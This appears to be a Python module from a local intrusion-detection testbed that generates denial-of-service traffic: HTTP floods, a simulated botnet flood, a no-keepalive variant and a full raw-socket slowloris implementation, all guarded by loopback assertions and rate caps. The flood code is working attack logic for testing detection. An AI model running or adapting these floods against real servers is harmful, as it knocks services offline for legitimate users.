"""Denial-of-service floods - CWE-400, MITRE T1499 / T1498.

A flood tries to exhaust the service so real users cannot reach it. Four
classic shapes are reproduced (all labelled ``dos`` in the taxonomy):

* ``dos``         - one source, high request rate, many concurrent connections,
  cache-busting ``GET /search?q=<random>`` so nothing is served from cache.
* ``ddos``        - the same, but spread over a *botnet* of 20-60 source IPs.
* ``slowloris``   - the opposite of volumetric: open many TCP connections and
  send request headers *very slowly*, never finishing, to tie up the server's
  connection slots. Implemented with raw asyncio sockets.
* ``nokeepalive`` - a brand new TCP connection for every request (expensive for
  the server because it pays the connection-setup cost each time).

Everything is strictly capped (``MAX_RATE``) and confined to loopback: the IDPS
and the app share this one laptop. The result reports the achieved rate, the
latency the attacker observed and the errors/blocks it hit.
"""
from __future__ import annotations

import asyncio
import random
import string
import time
from typing import Any
from urllib.parse import urlsplit

from aegis.attacks.common import (
    DEFAULT_TARGET, MAX_RATE, AttackConfig, AttackResult, Shot, drive, enc, make_config,
    new_result,
)
from aegis.core.safety import assert_loopback_ip, assert_loopback_url

FAMILY = "dos"
_DEFAULT_DURATION = 15.0
_VARIANTS = {"dos", "ddos", "slowloris", "nokeepalive"}


def _rand_q(rng: random.Random, k: int = 8) -> str:
    return "".join(rng.choices(string.ascii_lowercase + string.digits, k=k))


def _classify(result: AttackResult, shot: Shot, status: int, headers: Any, text: str, elapsed: float) -> None:
    if 200 <= status < 400:
        result.successes += 1          # a request that actually reached+left the app


def _http_flood_plan(cfg: AttackConfig):
    async def gen():
        rng = random.Random(cfg.seed or 0)
        i = 0
        while True:
            if i % 4 == 0:
                yield Shot("GET", "/", read_body=False)
            else:
                yield Shot("GET", f"/search?q={enc(_rand_q(rng))}", read_body=False)
            i += 1
    return gen()


async def _slowloris(cfg: AttackConfig, result: AttackResult) -> AttackResult:
    """Open many connections, trickle headers, never finish the request.

    We send a request line plus a few headers but omit the terminating blank
    line, then periodically send one more bogus header to keep each connection
    alive. The server keeps every half-open connection waiting, which is the
    whole point of the attack.
    """
    parts = urlsplit(cfg.target)
    host = (parts.hostname or "127.0.0.1")
    port = parts.port or 80
    assert_loopback_ip(host)
    src_ip = cfg.src_ips[0]
    n_conn = min(max(1, cfg.concurrency), 150)
    duration = cfg.duration or _DEFAULT_DURATION
    rng = random.Random(cfg.seed or 0)

    loop = asyncio.get_event_loop()
    stop = cfg.stop_event or asyncio.Event()
    t0 = loop.time()
    result.started = time.time()
    writers: list[asyncio.StreamWriter] = []
    opened = reset = 0

    async def open_one() -> None:
        nonlocal opened, reset
        try:
            _, writer = await asyncio.wait_for(
                asyncio.open_connection(host, port, local_addr=(src_ip, 0)), timeout=5.0
            )
            header = (
                f"GET /?{_rand_q(rng)} HTTP/1.1\r\n"
                f"Host: {host}:{port}\r\n"
                f"User-Agent: Mozilla/5.0 (slowloris)\r\n"
                f"Accept: text/html\r\n"
            )
            writer.write(header.encode("latin-1", "replace"))
            await writer.drain()
            writers.append(writer)
            opened += 1
            result.requests += 1
        except asyncio.CancelledError:
            raise
        except BaseException:
            reset += 1

    await asyncio.gather(*(open_one() for _ in range(n_conn)))
    if reset and result.first_block_s is None:
        result.first_block_s = loop.time() - t0

    interval = min(5.0, max(1.0, duration / 3.0))
    while loop.time() - t0 < duration and not stop.is_set():
        await asyncio.sleep(interval)
        for writer in list(writers):
            try:
                writer.write(f"X-a{rng.randint(0, 9999)}: keepalive\r\n".encode())
                await writer.drain()
            except Exception:
                writers.remove(writer)
                reset += 1
                if result.first_block_s is None:
                    result.first_block_s = loop.time() - t0

    held = len(writers)
    for writer in writers:
        try:
            writer.close()
        except Exception:
            pass
    await asyncio.gather(
        *(w.wait_closed() for w in writers), return_exceptions=True
    )
    result.duration_s = loop.time() - t0
    result.blocked = reset
    result.successes = held                 # connections still tying up the server
    result.details.update({
        "connections_opened": opened,
        "connections_held": held,
        "connections_reset": reset,
        "achieved_rate_rps": round(opened / result.duration_s, 2) if result.duration_s else 0.0,
    })
    return result


async def run(target: str = DEFAULT_TARGET, **kwargs: Any) -> AttackResult:
    """Run a flooding campaign against ``target`` (loopback only)."""
    assert_loopback_url(target)
    variant = kwargs.get("variant") if kwargs.get("variant") in _VARIANTS else "dos"
    kwargs["variant"] = variant
    if kwargs.get("duration") is None and kwargs.get("count") is None:
        kwargs["duration"] = _DEFAULT_DURATION

    if variant == "ddos":
        cfg = make_config(FAMILY, target, kwargs, variant=variant, rate=120.0,
                          concurrency=40, src_n=30, botnet=True)
        result = new_result(cfg, "flood")
        await drive(cfg, result, _http_flood_plan(cfg), _classify, max_rate=MAX_RATE)
        return result

    if variant == "slowloris":
        cfg = make_config(FAMILY, target, kwargs, variant=variant, rate=0.0,
                          concurrency=80, src_n=1)
        return await _slowloris(cfg, new_result(cfg, "flood"))

    if variant == "nokeepalive":
        kwargs["force_close"] = True
        cfg = make_config(FAMILY, target, kwargs, variant=variant, rate=60.0,
                          concurrency=20, src_n=1)
        result = new_result(cfg, "flood")
        await drive(cfg, result, _http_flood_plan(cfg), _classify, max_rate=MAX_RATE)
        return result

    # default: volumetric single-source HTTP flood
    cfg = make_config(FAMILY, target, kwargs, variant="dos", rate=120.0,
                      concurrency=80, src_n=1)
    result = new_result(cfg, "flood")
    await drive(cfg, result, _http_flood_plan(cfg), _classify, max_rate=MAX_RATE)
    return result
